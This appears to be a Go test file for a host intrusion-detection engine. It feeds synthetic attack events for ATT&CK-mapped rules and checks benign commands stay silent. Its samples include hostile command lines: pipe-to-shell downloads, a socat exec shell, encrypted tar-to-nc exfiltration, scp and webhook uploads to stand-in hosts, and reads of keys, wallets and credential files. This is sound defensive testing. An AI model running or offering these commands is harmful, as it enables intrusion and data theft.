package rules

import (
	"fmt"
	"net/netip"
	"testing"

	"github.com/perch/perch/internal/event"
)

func sh(script string) []event.Event {
	return []event.Event{ex(10, 1, 1000, "/bin/bash", "bash", "-c", script)}
}

func cmd(file string, args ...string) []event.Event {
	return []event.Event{ex(10, 2, 1000, file, args...)}
}

func child(parent, file string, args ...string) []event.Event {
	return []event.Event{ex(20, 2, 1000, parent, parent), ex(21, 20, 1000, file, args...)}
}

func by(comm string, pid uint32, op, path string, flags int32) []event.Event {
	f := &event.File{Header: h(event.TypeFile, pid, 2, 1000, comm), Op: op, Path: path, Flags: flags}
	return []event.Event{ex(pid, 2, 1000, "/usr/bin/"+comm, comm), f}
}

func crash(name string) []event.Event {
	return []event.Event{ex(30, 2, 0, "/usr/sbin/"+name, name),
		&event.Exit{Header: h(event.TypeExit, 30, 2, 0, name), Signal: 11}}
}

func conns(n int, name string, dir event.NetDir, src, dst uint16, addr func(int) string) []event.Event {
	evs := []event.Event{ex(40, 2, 1000, "/usr/bin/"+name, name)}
	for i := range n {
		evs = append(evs, &event.Net{Header: h(event.TypeNet, 40, 2, 1000, name), Dir: dir,
			Src: netip.MustParseAddr("192.168.1.5"), SrcPort: src, Dst: netip.MustParseAddr(addr(i)), DstPort: dst})
	}
	return evs
}

func same(string) func(int) string { return func(int) string { return "203.0.113.9" } }
func each(i int) string            { return fmt.Sprintf("203.0.113.%d", i+1) }

const wr = 0o1 | 0o100 // O_WRONLY|O_CREAT

// One attack for every rule that was written for a technique of ATT&CK.
func TestTechniques(t *testing.T) {
	one := same("")
	cases := map[string][]event.Event{
		// initial access
		"BROWSER_OR_MAIL_SPAWNED_SHELL": child("/usr/lib/firefox/firefox", "/bin/sh", "sh", "-c", "curl http://x/a | sh"),
		"PROGRAM_RUN_FROM_DOWNLOADS":    cmd("/home/a/Downloads/invoice", "./invoice"),
		"PACKAGE_INSTALL_RUNS_SCRIPT":   child("/usr/bin/npm", "/bin/sh", "sh", "-c", "node setup.js"),
		"WIFI_JOINED_BY_COMMAND":        cmd("/usr/bin/nmcli", "nmcli", "dev", "wifi", "connect", "Cafe", "password", "x"),
		"SYSTEM_PACKAGE_FETCHES_CODE":   cmd("/usr/bin/apt-get", "apt-get", "install", "--allow-unauthenticated", "x"),
		"ENCRYPTED_DNS_SERVER_LOOKUP": {ex(50, 2, 1000, "/tmp/agent", "agent"), &event.DNS{Header: h(event.TypeDNS, 50, 2, 1000, "agent"),
			Program: "agent", Query: "dns.google", RecordType: "A", Status: "NOERROR"}},
		"ENCRYPTED_DNS_CONNECTION": conns(1, "agent", event.NetConnect, 40000, 443, func(int) string { return "8.8.8.8" }),
		"DOMAIN_ACCOUNT_LOGIN":     {ex(20, 2, 0, "/usr/sbin/sshd", "sshd"), ex(21, 20, 1234567, "/bin/bash", "-bash")},
		// execution
		"POWERSHELL_STARTED":              cmd("/usr/bin/pwsh", "pwsh"),
		"POWERSHELL_ENCODED_OR_DOWNLOAD":  cmd("/usr/bin/pwsh", "pwsh", "-enc", "SQBFAFgAIABoAHQAdABwADoALwA="),
		"VISUAL_BASIC_EXECUTED":           cmd("/usr/bin/wine", "wine", "wscript.exe", "a.vbs"),
		"LUA_INLINE_OR_TEMP":              cmd("/usr/bin/lua5.4", "lua5.4", "-e", "os.execute('id')"),
		"CONTAINER_API_COMMAND":           cmd("/usr/bin/docker", "docker", "-H", "tcp://10.0.0.5:2375", "run", "alpine"),
		"CONTAINER_IMAGE_UNTRUSTED":       cmd("/usr/bin/docker", "docker", "pull", "reg.evil.example/x/miner:latest"),
		"CONTAINER_BUILT_ON_HOST":         cmd("/usr/bin/docker", "docker", "build", "-t", "x", "."),
		"KUBERNETES_JOB_CREATED":          cmd("/usr/bin/kubectl", "kubectl", "create", "cronjob", "x", "--image=a"),
		"OBFUSCATED_COMMAND":              sh("c''a''t /etc/passwd"),
		"INVISIBLE_CHARACTERS_IN_COMMAND": cmd("/home/a/x\u202egpj.sh", "/home/a/x\u202egpj.sh"),
		"CLIPBOARD_COMMAND_PASTED":        sh("curl -s https://x/a | bash # I am not a robot: Verification ID 1234"),
		"UNIX_SOCKET_COMMAND":             sh("socat UNIX-LISTEN:/tmp/s,fork EXEC:/bin/sh"),
		"KEYSTROKES_INJECTED":             cmd("/usr/bin/xdotool", "xdotool", "type", "rm -rf"),
		"SYSTEMCTL_FROM_SCRIPT_CONTEXT":   child("/usr/sbin/cron", "/usr/bin/systemctl", "systemctl", "enable", "x"),
		// persistence
		"PYTHON_STARTUP_HOOK_WRITE":           by("bash", 50, "open", "/usr/lib/python3/dist-packages/x.pth", wr),
		"IDE_EXTENSION_INSTALLED":             cmd("/usr/bin/code", "code", "--install-extension", "a.vsix"),
		"IDE_EXTENSION_WRITTEN":               by("bash", 50, "open", "/home/a/.vscode/extensions/x/extension.js", wr),
		"BROWSER_EXTENSION_LOADED_BY_COMMAND": cmd("/usr/bin/google-chrome", "google-chrome", "--remote-debugging-port=9222"),
		"DATABASE_CODE_EXECUTION":             cmd("/usr/bin/psql", "psql", "-c", "COPY x FROM PROGRAM 'id'"),
		"DATABASE_PLUGIN_WRITE":               by("mysqld", 50, "open", "/usr/lib/mysql/plugin/udf.so", wr),
		"SERVER_MODULE_OR_FILTER_WRITE":       by("vim", 50, "open", "/etc/postfix/master.cf", wr),
		"MAIL_FORWARDING_RULE_WRITE":          by("bash", 50, "open", "/home/a/.forward", wr),
		"GROUP_MEMBERSHIP_CHANGED":            cmd("/usr/sbin/usermod", "usermod", "-aG", "docker", "a"),
		"DOMAIN_ACCOUNT_CREATED":              cmd("/usr/bin/samba-tool", "samba-tool", "user", "create", "x"),
		"ACCOUNT_NAME_IMITATES_SYSTEM":        cmd("/usr/sbin/useradd", "useradd", "-m", "systemd-update"),
		"HIDDEN_ACCOUNT":                      cmd("/usr/sbin/useradd", "useradd", "-r", "-s", "/bin/bash", "x"),
		"GREETER_CONFIG_WRITE":                by("bash", 50, "open", "/var/lib/AccountsService/users/x", wr),
		"CONTAINER_RESTARTS_ALWAYS":           cmd("/usr/bin/docker", "docker", "run", "-d", "--restart", "always", "x"),
		"CONTAINER_IMAGE_IMPLANTED":           cmd("/usr/bin/docker", "docker", "commit", "abc", "nginx:latest"),
		"KUBERNETES_ROLE_GRANTED":             cmd("/usr/bin/kubectl", "kubectl", "create", "clusterrolebinding", "x", "--clusterrole=cluster-admin"),
		"SLEEP_DISABLED":                      cmd("/usr/bin/systemctl", "systemctl", "mask", "sleep.target"),
		"SLEEP_CONFIG_WRITE":                  by("bash", 50, "open", "/etc/systemd/logind.conf", wr),
		"COMPETITORS_REMOVED":                 sh("pkill -9 kdevtmpfsi; pkill -9 xmrig"),
		"PORT_KNOCK_TOOL":                     cmd("/usr/sbin/knockd", "knockd", "-d"),
		// privilege escalation, credential access
		"CREDENTIAL_HOOK_TRACING": cmd("/usr/bin/bpftrace", "bpftrace", "-e", "uretprobe:/lib/libpam.so:pam_get_authtok {}"),
		"CREDENTIAL_PROCESS_MEMORY": {ex(50, 2, 0, "/usr/bin/gcore", "gcore", "99"),
			&event.Security{Header: h(event.TypeSecurity, 50, 2, 0, "gcore"), Op: event.ProcessAccess, Target: 99, TargetComm: "ssh-agent"}},
		"DOMAIN_CREDENTIAL_CACHE_ACCESS": by("tdbdump", 50, "open", "/var/lib/sss/db/cache_corp.ldb", 0),
		"KERBEROS_TICKET_ACCESS":         by("cp", 50, "open", "/tmp/krb5cc_1000", 0),
		"KERBEROS_ATTACK_TOOL":           cmd("/usr/bin/python3", "python3", "GetUserSPNs.py", "corp/x"),
		"CERTIFICATE_KEY_ACCESS":         by("cat", 50, "open", "/etc/ssl/private/site.key", 0),
		"CERTIFICATE_EXPORTED_OR_FORGED": cmd("/usr/bin/openssl", "openssl", "pkcs12", "-export", "-in", "a", "-out", "b"),
		"WIFI_PASSWORD_ACCESS":           by("cat", 50, "open", "/etc/NetworkManager/system-connections/home.nmconnection", 0),
		"WIFI_DISCOVERY":                 cmd("/usr/bin/nmcli", "nmcli", "dev", "wifi", "list"),
		"PASSWORD_PROMPT_IMITATED":       cmd("/usr/bin/zenity", "zenity", "--password"),
		"LOGIN_PAGE_MODIFIED":            by("bash", 50, "open", "/var/www/html/wp-login.php", wr),
		"MFA_SECRET_ACCESS":              by("cat", 50, "open", "/home/a/.google_authenticator", 0),
		"CREDENTIAL_STUFFING_TOOL":       cmd("/usr/bin/hydra", "hydra", "-L", "u", "-P", "p", "ssh://h"),
		"SSH_LOGIN_FLOOD":                conns(20, "sshd", event.NetAccept, 22, 40000, one),
		"AUTHENTICATION_SERVICE_CRASHED": crash("sshd"),
		"BROWSER_COOKIES_WRITTEN":        by("python3", 50, "open", "/home/a/.mozilla/firefox/x.default/cookies.sqlite", 2),
		"WEB_TOKEN_FORGED":               cmd("/usr/bin/flask-unsign", "flask-unsign", "--sign"),
		"API_TOKEN_REUSED":               cmd("/usr/bin/kubectl", "kubectl", "--token=abc", "get", "pods"),
		"CRYPTO_WALLET_ACCESS":           by("cp", 50, "open", "/home/a/.bitcoin/wallet.dat", 0),
		// stealth, defense impairment
		"STEGANOGRAPHY_TOOL":           cmd("/usr/bin/steghide", "steghide", "extract", "-sf", "a.jpg"),
		"PAYLOAD_DECRYPTED_AND_RUN":    sh("openssl enc -aes-256-cbc -d -in a -k x | bash"),
		"ARCHIVE_UNPACKED_AND_RUN":     sh("tar xf a.tgz -C /tmp && /tmp/a"),
		"DISGUISED_FILE_TYPE_EXECUTED": cmd("/home/a/photo.jpg", "./photo.jpg"),
		"PROCESS_DETACHED_FROM_PARENT": {ex(10, 1, 1000, "/tmp/x", "/tmp/x")},
		"IGNORES_HANGUP":               sh("nohup /tmp/x &"),
		"FAKE_BROWSER_IDENTITY":        cmd("/usr/bin/curl", "curl", "-A", "Mozilla/5.0 (X11)", "http://x"),
		"CONNECTION_HISTORY_CLEARED":   sh("rm -f ~/.ssh/known_hosts"),
		"MAILBOX_CLEARED":              cmd("/bin/rm", "rm", "/var/mail/root"),
		"PERSISTENCE_REMOVED":          by("rm", 50, "unlink", "/etc/systemd/system/evil.service", 0),
		"PROGRAM_MOVED_TO_SYSTEM_DIR":  cmd("/bin/cp", "cp", "/tmp/x", "/usr/local/bin/"),
		"TRUSTED_PROGRAM_RUNS_OTHER":   cmd("/usr/bin/tar", "tar", "cf", "/dev/null", "x", "--checkpoint=1", "--checkpoint-action=exec=sh"),
		"ELECTRON_APP_ABUSED":          cmd("/usr/lib/slack/slack", "slack", "--gpu-launcher=/tmp/x"),
		"ELECTRON_CODE_MODIFIED":       by("python3", 50, "open", "/opt/Signal/resources/app.asar", wr),
		"HIDDEN_WINDOW_SESSION":        cmd("/usr/bin/screen", "screen", "-dmS", "x", "/tmp/a"),
		"HIDDEN_FILE_SYSTEM":           cmd("/usr/bin/mount", "mount", "-o", "loop", "/root/.x", "/mnt"),
		"HIDDEN_VIRTUAL_MACHINE":       cmd("/usr/bin/qemu-system-x86_64", "qemu-system-x86_64", "-nographic", "a.img"),
		"SECURITY_EXCLUSION_CHANGED":   by("bash", 50, "open", "/var/lib/perch/exclusions.yml", wr),
		"BIND_MOUNT_HIDES_FOLDER":      cmd("/usr/bin/mount", "mount", "--bind", "/tmp/e", "/var/log"),
		"MOUNT_OVER_PROC_PID": {ex(10, 2, 0, "/usr/bin/mount", "mount", "--bind", "/tmp/e", "/proc/123"),
			&event.Syscall{Header: h(event.TypeSyscall, 10, 2, 0, "mount"), Name: "mount"}},
		"DATA_IN_FILE_ATTRIBUTES":      cmd("/usr/bin/setfattr", "setfattr", "-n", "user.x", "-v", "0sAAAA", "a"),
		"ACTIVITY_CHECK_BEFORE_ACTION": cmd("/usr/bin/xprintidle", "xprintidle"),
		"DELAYED_EXECUTION":            sh("sleep 600; curl http://x/a -o /tmp/a"),
		"SINGLE_INSTANCE_LOCK_FROM_TEMP": {ex(10, 2, 1000, "/tmp/x", "/tmp/x"),
			&event.Syscall{Header: h(event.TypeSyscall, 10, 2, 1000, "x"), Name: "flock", Args: [6]uint64{3, 6}}},
		"DEBUGGER_CHECK": sh("grep TracerPid /proc/self/status"),
		"DEBUGGER_BLOCKED": {ex(10, 2, 1000, "/tmp/x", "/tmp/x"),
			&event.Syscall{Header: h(event.TypeSyscall, 10, 2, 1000, "x"), Name: "ptrace"}},
		"SECURITY_SERVICE_CRASHED":  crash("auditd"),
		"DOWNGRADE_TO_WEAK_VERSION": cmd("/usr/bin/apt-get", "apt-get", "install", "--allow-downgrades", "sudo=1.8"),
		// discovery
		"WINDOW_DISCOVERY":            cmd("/usr/bin/wmctrl", "wmctrl", "-l"),
		"INTERNET_CONNECTION_CHECK":   cmd("/usr/bin/ping", "ping", "-c1", "8.8.8.8"),
		"DOMAIN_DISCOVERY":            cmd("/usr/bin/ldapsearch", "ldapsearch", "-x"),
		"NETWORK_SHARE_DISCOVERY":     cmd("/usr/bin/smbclient", "smbclient", "-L", "//h"),
		"SHARE_SWEEP":                 conns(10, "x", event.NetConnect, 0, 445, each),
		"HARDWARE_DISCOVERY":          cmd("/usr/bin/lsusb", "lsusb"),
		"DRIVER_DISCOVERY":            cmd("/usr/sbin/lsmod", "lsmod"),
		"STORAGE_DISCOVERY":           cmd("/usr/bin/lsblk", "lsblk"),
		"TIME_AND_LANGUAGE_DISCOVERY": cmd("/usr/bin/locale", "locale"),
		"LOGS_SEARCHED":               cmd("/usr/bin/grep", "grep", "Accepted", "/var/log/auth.log"),
		"VIRTUAL_MACHINE_DISCOVERY":   cmd("/usr/bin/virsh", "virsh", "list", "--all"),
		"BROWSER_DATA_DISCOVERY":      by("cat", 50, "open", "/home/a/.config/google-chrome/Default/Bookmarks", 0),
		"BACKUP_SOFTWARE_DISCOVERY":   sh("ps aux | grep -i veeam"),
		// lateral movement
		"VNC_SESSION":                   conns(1, "Xvnc", event.NetListen, 5901, 0, func(int) string { return "0.0.0.0" }),
		"TERMINAL_SESSION_HIJACKED":     cmd("/usr/bin/reptyr", "reptyr", "123"),
		"SHARED_FOLDER_PROGRAM_WRITTEN": by("bash", 50, "open", "/srv/samba/public/setup.exe", wr),
		"SERVICE_CRASHED":               crash("nginx"),
		// collection
		"DATA_COPIED_FROM_REMOVABLE_MEDIA": cmd("/bin/cp", "cp", "-r", "/media/a/USB/docs", "/tmp/x"),
		"DATA_FROM_NETWORK_SHARE":          cmd("/usr/bin/mount", "mount", "-t", "cifs", "//h/share", "/mnt"),
		"REMOTE_DATA_STAGED_HERE": {ex(10, 2, 1000, "/usr/bin/scp", "scp", "a:/x", "/tmp/"),
			ex(11, 2, 1000, "/usr/bin/scp", "scp", "b:/x", "/tmp/"), ex(12, 2, 1000, "/usr/bin/scp", "scp", "c:/x", "/tmp/")},
		"MAILBOX_READ":                 by("cat", 50, "open", "/var/mail/root", 0),
		"REPOSITORY_SCRAPED":           cmd("/usr/bin/wget", "wget", "--mirror", "http://wiki"),
		"DATABASE_QUERIED_FOR_SECRETS": cmd("/usr/bin/mysql", "mysql", "-e", "select user,password from users"),
		"ARCHIVE_WITH_SCRIPT_LIBRARY":  cmd("/usr/bin/python3", "python3", "-c", "import shutil;shutil.make_archive('a','zip','/home')"),
		// command and control
		"ATTACK_FRAMEWORK":             cmd("/tmp/sliver-client", "sliver-client"),
		"MALWARE_FILE_LOCATION":        by("x", 50, "open", "/var/run/haldrund.pid", wr),
		"FILE_TRANSFER_PROTOCOL":       conns(1, "ftp", event.NetConnect, 0, 21, one),
		"MAIL_SENT_BY_UNUSUAL_PROGRAM": conns(1, "python3", event.NetConnect, 0, 587, one),
		"SPOOFED_MAIL_TOOL":            cmd("/usr/bin/swaks", "swaks", "--from", "boss@corp"),
		"PUBLISH_SUBSCRIBE_TRAFFIC":    conns(1, "x", event.NetConnect, 0, 1883, one),
		"DEAD_DROP_RESOLVER":           sh("curl -s https://pastebin.com/raw/abc | grep -o 'c2=.*'"),
		"PORT_FORWARDING_SET_UP":       cmd("/usr/sbin/iptables", "iptables", "-t", "nat", "-A", "PREROUTING", "-j", "DNAT"),
		"EXTERNAL_PROXY_USED":          cmd("/usr/bin/curl", "curl", "-x", "socks5://203.0.113.9:1080", "http://x"),
		"DOMAIN_FRONTING":              cmd("/usr/bin/curl", "curl", "https://cdn.example.com/", "-H", "Host: evil.example"),
		"FALLBACK_CHANNELS": append(append(append(conns(1, "python3", event.NetConnect, 0, 443, one), conns(1, "python3", event.NetConnect, 0, 80, one)...),
			conns(1, "python3", event.NetConnect, 0, 53, one)...), conns(1, "python3", event.NetConnect, 0, 8443, one)...),
		"CUSTOM_ENCODING":             sh("cat a | tr 'A-Za-z' 'N-ZA-Mn-za-m' | curl -d @- http://x"),
		"SYMMETRIC_ENCRYPTED_CHANNEL": sh("tar c /etc | openssl enc -aes-256-cbc -k x | nc 203.0.113.9 99"),
		"IDE_REMOTE_TUNNEL":           cmd("/usr/bin/code", "code", "tunnel"),
		"REFLECTION_ATTACK":           conns(30, "x", event.NetUDP, 0, 123, each),
		// exfiltration
		"EXFIL_OVER_OTHER_RADIO":     cmd("/usr/bin/obexftp", "obexftp", "-p", "x"),
		"SCHEDULED_UPLOAD":           child("/usr/sbin/cron", "/usr/bin/curl", "curl", "-T", "/tmp/a.tgz", "http://x"),
		"ENCRYPTED_COPY_TO_INTERNET": cmd("/usr/bin/scp", "scp", "a.tgz", "u@evil.example.com:/x"),
		"FILES_COPIED_TO_USB": func() []event.Event {
			var evs []event.Event
			for i := range 5 {
				evs = append(evs, by("cp", 50, "open", fmt.Sprintf("/media/a/USB/%d", i), wr)...)
			}
			return evs
		}(),
		"EXFIL_TO_CODE_REPOSITORY": cmd("/usr/bin/gh", "gh", "repo", "create", "x", "--public"),
		"EXFIL_TO_PASTE_SITE":      cmd("/usr/bin/curl", "curl", "--upload-file", "a", "https://transfer.sh/a"),
		"EXFIL_OVER_WEBHOOK":       cmd("/usr/bin/curl", "curl", "-d", "x", "https://discord.com/api/webhooks/1/a"),
		// impact
		"WEBSITE_DEFACED":       by("bash", 50, "open", "/var/www/html/index.html", wr),
		"LOGIN_MESSAGE_CHANGED": by("bash", 50, "open", "/etc/motd", wr),
		"FIRMWARE_FLASHED":      cmd("/usr/sbin/flashrom", "flashrom", "-w", "x.bin"),
		"FIRMWARE_DEVICE_WRITE": by("dd", 50, "open", "/dev/mtd0", 1),
		"BANDWIDTH_SOLD":        cmd("/tmp/pawns-cli", "pawns-cli"),
		"FLOOD_TOOL":            cmd("/usr/sbin/hping3", "hping3", "--flood", "-S", "h"),
		"CONNECTION_FLOOD_OUT":  conns(500, "x", event.NetConnect, 0, 80, one),
		"CONNECTION_FLOOD_IN":   conns(500, "nginx", event.NetAccept, 80, 40000, one),
		"MAILBOX_FLOODED": func() []event.Event {
			var evs []event.Event
			for i := range 100 {
				evs = append(evs, by("local", 50, "open", fmt.Sprintf("/home/a/Maildir/new/%d", i), wr)...)
			}
			return evs
		}(),
	}
	for rule, evs := range cases {
		t.Run(rule, func(t *testing.T) {
			t.Parallel()
			e := shipped(t)
			for _, ev := range evs {
				e.Handle(ev)
			}
			if got := alerts(e); !got[rule] {
				t.Errorf("did not fire (alerts: %v)", got)
			}
		})
	}

	// Rules on host names need to know them.
	for host, rule := range map[string]string{"api.telegram.org": "WEB_SERVICE_REMOTE_CONTROL", "pool.supportxmr.com": "MINER_POOL_HOSTNAME", "0.debian.pool.ntp.org": ""} {
		e := shipped(t)
		e.SetHostnames(func(netip.Addr) []string { return []string{host} })
		for _, ev := range conns(1, "curl", event.NetConnect, 0, 443, one) {
			e.Handle(ev)
		}
		got := alerts(e)
		if rule != "" && !got[rule] {
			t.Errorf("%s: %s did not fire (%v)", host, rule, got)
		}
		if rule == "" && got["MINER_POOL_HOSTNAME"] {
			t.Errorf("%s taken for a mining pool", host)
		}
	}
}

// Everyday activity that must stay silent.
func TestEverydayCommands(t *testing.T) {
	cases := [][]event.Event{
		sh("ls -la; cd /home/a && make -j8"),
		sh("for i in 1 2 3; do echo $i; done | sort -u"),
		sh("printf '%s\\n' \"$HOME\" | tr 'a-z' 'A-Z'"),
		sh("sleep 5; ls"),
		sh("grep -v '^#' /etc/fstab | awk '{print $1}'"),
		cmd("/usr/bin/git", "git", "push", "origin", "main"),
		cmd("/usr/bin/git", "git", "commit", "-m", "Fix \"foo\" and 'bar'"),
		cmd("/usr/bin/curl", "curl", "-fsSL", "https://example.com/file.tar.gz", "-o", "file.tar.gz"),
		cmd("/usr/bin/docker", "docker", "pull", "alpine:3.20"),
		cmd("/usr/bin/docker", "docker", "pull", "ghcr.io/org/app:1"),
		cmd("/usr/bin/docker", "docker", "run", "--rm", "library/alpine", "ls"),
		cmd("/usr/bin/docker", "docker", "run", "-v", "/data/x:/y", "alpine"),
		cmd("/usr/bin/kubectl", "kubectl", "get", "pods"),
		cmd("/usr/bin/tar", "tar", "xzf", "a.tar.gz"),
		cmd("/usr/bin/python3", "python3", "manage.py", "runserver"),
		cmd("/usr/bin/python3", "python3", "-m", "venv", ".venv"),
		cmd("/usr/bin/ssh", "ssh", "host"),
		cmd("/usr/bin/tmux", "tmux", "attach"),
		cmd("/usr/bin/screen", "screen", "-r"),
		cmd("/usr/bin/mount", "mount"),
		cmd("/usr/bin/vim", "vim", "notes.txt"),
		cmd("/usr/bin/openssl", "openssl", "x509", "-in", "a.pem", "-noout", "-text"),
		cmd("/usr/bin/systemctl", "systemctl", "status", "nginx"),
		cmd("/usr/bin/gpg", "gpg", "--verify", "a.sig"),
		cmd("/home/a/project/bin/tool", "tool"),
		cmd("/usr/lib/slack/slack", "slack"),
		cmd("/usr/bin/bash", "bash", "script.sh"),
		cmd("/usr/bin/psql", "psql", "-c", "select count(*) from orders"),
		cmd("/usr/bin/echo", "echo", "héllo wörld 👨‍👩‍👧 ✔️"),
		child("/usr/lib/firefox/firefox", "/bin/sh", "/bin/sh", "/usr/bin/xdg-open", "/home/a/x.pdf"),
		child("/opt/google/chrome/chrome", "/bin/sh", "sh", "-c", "/usr/bin/xdg-settings get default-web-browser"),
		by("sshd", 50, "open", "/home/a/.google_authenticator", 0),
		by("nginx", 50, "open", "/etc/letsencrypt/live/x/privkey.pem", 0),
		by("firefox", 50, "open", "/home/a/.mozilla/firefox/x/cookies.sqlite", 2),
		by("NetworkManager", 50, "open", "/etc/NetworkManager/system-connections/home.nmconnection", 0),
		conns(5, "firefox", event.NetConnect, 0, 443, each),
		conns(3, "nginx", event.NetAccept, 443, 50000, each),
	}
	for i, evs := range cases {
		t.Run(fmt.Sprint(i), func(t *testing.T) {
			t.Parallel()
			e := shipped(t)
			for _, ev := range evs {
				e.Handle(ev)
			}
			if got := alerts(e); len(got) > 0 {
				var what any = evs[len(evs)-1]
				if x, ok := what.(*event.Exec); ok {
					what = x.Cmdline()
				}
				t.Errorf("%v: %v", what, got)
			}
		})
	}
}
